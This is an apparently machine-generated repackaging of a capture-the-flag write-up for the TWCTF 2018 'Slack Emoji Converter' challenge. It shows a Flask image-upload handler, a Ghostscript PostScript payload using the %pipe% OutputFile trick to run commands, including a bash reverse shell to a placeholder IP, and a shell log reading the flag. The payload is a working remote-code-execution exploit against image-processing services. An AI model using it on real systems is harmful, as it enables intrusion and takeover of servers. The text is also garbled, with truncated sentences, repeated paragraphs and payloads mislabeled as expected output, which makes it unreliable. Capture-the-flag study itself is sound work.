# Slack Emoji Converter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFA757063A5037B9`
> Repository: pwning/public-writeup
> Original path: twctf2018/emoji/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/twctf2018/emoji/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Twctf 2018
**Difficulty:** 

## Description

For this problem, we are given a surprisingly basic website. It allows you to upload an image, and it returns a rescaled image with the same contents but suitable for a slack emoji. Upon poking at the client source, we notice a commented out link for /source. Upon navigation, we see the python source code for this problem.

## Concept

The actual problem itself is surprisingly simple. The total source is under 50 lines of python, and a lot of that is boilerplate. The only interesting lines are these At first glance, this seems relatively safe. All it does is save the image from the file handler, then load it into PIL. Then, once PIL has it, it resizes the image, saves it again and then reads it as binary and serves it in the response. While the file passing around seems odd at first, its worth noting that PIL doesn't obviously support loading and saving images from buffers. In reality, this can be done using BufIO, but it is not unusual to see hacks like these in the wild. The other interesting thing is that the filename g

## Objective

Reproduce the documented solution for Slack Emoji Converter and recover the flag.

## Prerequisites

- For this problem, we are given a surprisingly basic website. It allows you to upload an image, and it returns a rescaled image with the same contents but suitable for a slack emoji. Upon poking at the client source, we notice a commented out link for /source. Upon navigation, we see the python source code for this problem.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)

## Tools

python, file

## Phases

### analysis: Analysis

The actual problem itself is surprisingly simple. The total source is under 50 lines of python, and a lot of that is boilerplate. The only interesting lines are these At first glance, this seems relatively safe. All it does is save the image from the file handler, then load it into PIL. Then, once PIL has it, it resizes the image, saves it again and then reads it as binary and serves it in the response. While the file passing around seems odd at first, its worth noting that PIL doesn't obviously

```python
@app.route('/conv', methods=['POST'])
def conv():
    f = request.files.get('image', None)
    if not f:
        return redirect(url_for('index'))
    ext = f.filename.split('.')[-1]
    fname = tempfile.mktemp("emoji")
    fname = "{}.{}".format(fname, ext)
    f.save(fname)
    img = Image.open(fname)
    w, h = img.size
    r = 128/max(w, h)
    newimg = img.resize((int(w*r), int(h*r)))
    newimg.save(fname)
    response = make_response()
    response.data = open(fname, "rb").read()
    response.headers['Content-Disposition'] = 'attachment; filename=emoji_{}'.format(f.filename)
    os.unlink(fname)
    return response
```

**Expected:** %!PS-Adobe-2.0
%%BoundingBox: -0 -0 1000 1000

userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
...
%!PS-Adobe-2.0
%%BoundingBox: -0 -0 1000 1000

userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%bash -c 'bash -i >& /dev/tcp/XXX.XXX.XXX.XXX/12345 0>&1') currentdevice putdeviceprops

### analysis: Analysis (command 2)

The actual problem itself is surprisingly simple. The total source is under 50 lines of python, and a lot of that is boilerplate. The only interesting lines are these At first glance, this seems relatively safe. All it does is save the image from the file handler, then load it into PIL. Then, once PIL has it, it resizes the image, saves it again and then reads it as binary and serves it in the response. While the file passing around seems odd at first, its worth noting that PIL doesn't obviously

```bash
emoji@emoji-57f556ff55-92ww8:/srv/emoji$ ls
app.py
templates
uwsgi.ini
emoji@emoji-57f556ff55-92ww8:/srv/emoji$ cat /flag
<REDACTED_FLAG>
```

**Expected:** %!PS-Adobe-2.0
%%BoundingBox: -0 -0 1000 1000

userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
...
%!PS-Adobe-2.0
%%BoundingBox: -0 -0 1000 1000

userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%bash -c 'bash -i >& /dev/tcp/XXX.XXX.XXX.XXX/12345 0>&1') currentdevice putdeviceprops

## Source

- Repository: `pwning/public-writeup`
- Path: `twctf2018/emoji/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/twctf2018/emoji/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
